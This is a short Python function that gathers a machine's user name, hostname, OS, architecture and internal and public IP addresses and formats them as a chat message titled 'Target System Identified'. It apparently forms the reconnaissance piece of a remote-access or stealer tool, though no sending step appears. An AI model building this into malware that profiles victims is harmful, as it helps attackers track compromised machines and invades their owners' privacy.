import os
import platform
import socket
import getpass
import requests

def get_system_info():
    """Gathers information about the target system."""
    try:
        public_ip = requests.get('https://api.ipify.org', timeout=5).text
    except:
        public_ip = "Unknown (No Internet)"

    info = {
        "User": getpass.getuser(),
        "Hostname": socket.gethostname(),
        "OS": f"{platform.system()} {platform.release()}",
        "Architecture": platform.machine(),
        "Internal IP": socket.gethostbyname(socket.gethostname()),
        "Public IP": public_ip
    }
    
    # Format as a nice string
    msg = "🖥️ **Target System Identified**\n"
    msg += f"👤 **User:** `{info['User']}`\n"
    msg += f"🏠 **Hostname:** `{info['Hostname']}`\n"
    msg += f"💿 **OS:** `{info['OS']}` (`{info['Architecture']}`)\n"
    msg += f"🌐 **Internal IP:** `{info['Internal IP']}`\n"
    msg += f"🌎 **Public IP:** `{info['Public IP']}`\n"
    
    return msg
